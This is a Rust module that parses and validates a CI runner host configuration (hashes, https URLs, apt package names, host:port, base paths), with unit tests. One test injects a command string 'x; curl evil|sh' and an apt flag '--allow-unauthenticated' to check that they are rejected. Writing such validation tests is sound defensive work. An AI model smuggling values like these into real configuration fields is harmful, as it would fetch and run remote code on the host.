use serde::Deserialize;
use std::path::{Path, PathBuf};

/// Load a runner configuration using the configuration type's parser.
pub(super) fn load_toml<T>(
    path: &Path,
    parse: impl FnOnce(&str) -> Result<T, String>,
) -> Result<T, String> {
    let text =
        std::fs::read_to_string(path).map_err(|e| format!("config {}: {e}", path.display()))?;
    parse(&text)
}

/// Decode a runner configuration with the shared diagnostic format.
pub(super) fn parse_toml<T: serde::de::DeserializeOwned>(text: &str) -> Result<T, String> {
    toml::from_str(text).map_err(|e| format!("config: {e}"))
}

#[derive(Deserialize, Clone, Debug, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct Config {
    #[serde(default = "default_prefix")]
    pub user_prefix: String,
    pub count: Option<u32>,
    #[serde(default = "default_home_base")]
    pub home_base: PathBuf,
    #[serde(default = "default_temporal")]
    pub temporal_test_address: String,
    #[serde(default = "default_packages")]
    pub apt_packages: Vec<String>,
    pub actions_runner: ActionsRunner,
    pub python_seed: PythonSeed,
    pub repository_runner: Option<Registration>,
}

#[derive(Clone, Debug, Deserialize, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct Registration {
    pub repository: String,
    pub user_index: u32,
    pub label: String,
}
#[derive(Deserialize, Clone, Debug, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct ActionsRunner {
    pub version: String,
    pub url: String,
    pub sha256: String,
}
#[derive(Deserialize, Clone, Debug, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct PythonSeed {
    pub version: String,
    pub url: String,
    pub size: u64,
    pub sha256: String,
    pub requirements_file: Option<PathBuf>,
    #[serde(default = "default_tool_cache")]
    pub tool_cache: PathBuf,
}

fn default_prefix() -> String {
    "runner".into()
}
fn default_home_base() -> PathBuf {
    "/home".into()
}
fn default_temporal() -> String {
    "127.0.0.1:1".into()
}
fn default_tool_cache() -> PathBuf {
    "/opt/hostedtoolcache".into()
}
fn default_packages() -> Vec<String> {
    [
        "protobuf-compiler",
        "libprotobuf-dev",
        "git",
        "curl",
        "build-essential",
    ]
    .map(String::from)
    .to_vec()
}

impl Config {
    /// Read and validate the host runner configuration.
    pub fn load(path: &Path) -> Result<Config, String> {
        load_toml(path, Self::parse)
    }
    /// Decode and validate the host runner configuration.
    pub fn parse(text: &str) -> Result<Config, String> {
        let config: Config = parse_toml(text)?;
        config.validate()?;
        Ok(config)
    }
    pub fn user_names(&self, count: u32) -> Vec<String> {
        (1..=count)
            .map(|n| format!("{}{n}", self.user_prefix))
            .collect()
    }
    pub fn home(&self, user: &str) -> PathBuf {
        self.home_base.join(user)
    }
    pub fn seed_dir(&self) -> PathBuf {
        self.python_seed.tool_cache.join("Python")
    }
    pub fn seed_python(&self) -> PathBuf {
        self.seed_dir()
            .join(&self.python_seed.version)
            .join("x64/bin/python")
    }
    /// Validate all host inputs before they reach privileged filesystem or process operations.
    fn validate(&self) -> Result<(), String> {
        let word = |s: &str| {
            !s.is_empty()
                && !s.chars().all(|c| c == '.')
                && s.chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        };
        let first_alpha = self
            .user_prefix
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_lowercase());
        if !first_alpha
            || !self
                .user_prefix
                .chars()
                .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
        {
            return Err("config: user_prefix must be [a-z][a-z0-9_]*".into());
        }
        if !word(&self.actions_runner.version) || !word(&self.python_seed.version) {
            return Err("config: versions may only hold letters, digits, . _ -".into());
        }
        for (name, sha) in [
            ("actions_runner.sha256", &self.actions_runner.sha256),
            ("python_seed.sha256", &self.python_seed.sha256),
        ] {
            if !super::download::valid_hash(sha) {
                return Err(format!("config: {name} must be 64 lowercase hex digits"));
            }
        }
        for (name, url) in [
            ("actions_runner.url", &self.actions_runner.url),
            ("python_seed.url", &self.python_seed.url),
        ] {
            if !url.starts_with("https://") {
                return Err(format!("config: {name} must be an https URL"));
            }
        }
        if self.python_seed.size == 0 {
            return Err("config: python_seed.size must be set".into());
        }
        if self.apt_packages.iter().any(|p| !apt_name(p)) {
            return Err("config: apt_packages holds an invalid package name".into());
        }
        if !host_port(&self.temporal_test_address) {
            return Err("config: temporal_test_address must be host:port".into());
        }
        if !valid_base_dir(&self.home_base) || !valid_base_dir(&self.python_seed.tool_cache) {
            return Err(
                "config: home_base and tool_cache must be absolute paths with at least two components"
                    .into(),
            );
        }
        if self.count == Some(0) || self.count.is_some_and(|c| c > 64) {
            return Err("config: count must be 1..=64".into());
        }
        if let Some(runner) = &self.repository_runner {
            if !super::queue::repository_slug(&runner.repository)
                || !(1..=self.count.unwrap_or(64)).contains(&runner.user_index)
                || !super::queue::per_runner_label(&runner.label)
            {
                return Err("config: repository_runner needs an owner/repo, a prepared user index, and one approved label".into());
            }
        }
        Ok(())
    }
}

fn valid_base_dir(p: &Path) -> bool {
    p.is_absolute()
        && p.components().count() >= 2
        && !p.components().any(|c| c == std::path::Component::ParentDir)
}

fn apt_name(p: &str) -> bool {
    p.chars()
        .next()
        .is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
        && p.chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '+' | '.' | '-'))
}

fn host_port(a: &str) -> bool {
    match a.rsplit_once(':') {
        Some((h, port)) => {
            !h.is_empty()
                && h.chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-'))
                && !port.is_empty()
                && port.len() <= 5
                && port.chars().all(|c| c.is_ascii_digit())
        }
        None => false,
    }
}

#[cfg(test)]
pub(crate) fn sample() -> Config {
    Config::parse(include_str!(
        "../../../../docs/operations/ci-runners.example.toml"
    ))
    .expect("example config parses")
}

#[cfg(test)]
mod tests {
    use super::*;
    /// Parse real enrollment settings and reject each invalid identity coordinate.
    #[test]
    fn repository_runner_config_requires_an_approved_identity() {
        let example = include_str!("../../../../docs/operations/ci-runners.example.toml");
        let valid = format!(
            r#"count = 2
{example}
[repository_runner]
repository = "fixture/project"
user_index = 2
label = "plangraph-linux-dell"
"#
        );
        assert_eq!(
            Config::parse(&valid).unwrap().repository_runner,
            Some(Registration {
                repository: "fixture/project".into(),
                user_index: 2,
                label: "plangraph-linux-dell".into(),
            })
        );
        for (from, to) in [
            ("fixture/project", "fixture/project/extra"),
            ("user_index = 2", "user_index = 0"),
            ("user_index = 2", "user_index = 3"),
            (
                "\nlabel = \"plangraph-linux-dell\"",
                "\nlabel = \"synthetic-private\"",
            ),
        ] {
            let invalid = valid.replacen(from, to, 1);
            assert_ne!(invalid, valid);
            assert!(
                Config::parse(&invalid)
                    .unwrap_err()
                    .contains("repository_runner"),
                "{to}"
            );
        }
    }
    #[test]
    fn example_parses_with_defaults() {
        let c = sample();
        assert_eq!(c.user_names(2), ["runner1", "runner2"]);
        assert_eq!(c.apt_packages.len(), 5);
    }
    #[test]
    fn rejects_bad_sha_url_and_unknown_keys() {
        let ok = include_str!("../../../../docs/operations/ci-runners.example.toml");
        let bad_sha = ok.replacen(&sample().actions_runner.sha256, "ABC", 1);
        assert!(Config::parse(&bad_sha).unwrap_err().contains("sha256"));
        let bad_url = ok.replacen("https://", "http://", 1);
        assert!(Config::parse(&bad_url).unwrap_err().contains("https"));
        assert!(Config::parse(&format!("bogus = 1\n{ok}")).is_err());
    }
    #[test]
    fn rejects_injection_in_address_apt_and_dot_versions() {
        let ok = include_str!("../../../../docs/operations/ci-runners.example.toml");
        let addr = sample().temporal_test_address;
        let bad = ok.replacen(&addr, "x; curl evil|sh", 1);
        assert!(Config::parse(&bad)
            .unwrap_err()
            .contains("temporal_test_address"));
        let pkg = sample().apt_packages[0].clone();
        for evil in ["--allow-unauthenticated", "x+;y"] {
            let bad = ok.replacen(&format!("\"{pkg}\""), &format!("\"{evil}\""), 1);
            assert!(
                Config::parse(&bad).unwrap_err().contains("apt_packages"),
                "{evil}"
            );
        }
        let v = sample().python_seed.version;
        let bad = ok.replacen(&format!("\"{v}\""), "\"..\"", 1);
        assert!(Config::parse(&bad).is_err());
    }
    #[test]
    fn rejects_root_or_single_component_home_base_and_tool_cache() {
        let ok = include_str!("../../../../docs/operations/ci-runners.example.toml");
        for bad_path in ["/", "/.", "/..", "/a/..", "relative/dir"] {
            let bad_tc = ok.replacen("\"/opt/hostedtoolcache\"", &format!("\"{bad_path}\""), 1);
            assert!(
                Config::parse(&bad_tc).unwrap_err().contains("tool_cache"),
                "tool_cache={bad_path} should fail"
            );
            let bad_hb = ok.replacen("\"/home\"", &format!("\"{bad_path}\""), 1);
            assert!(
                Config::parse(&bad_hb).unwrap_err().contains("home_base"),
                "home_base={bad_path} should fail"
            );
        }
        let ok_two = ok.replacen("\"/opt/hostedtoolcache\"", "\"/cache\"", 1);
        assert!(Config::parse(&ok_two).is_ok());
    }
}
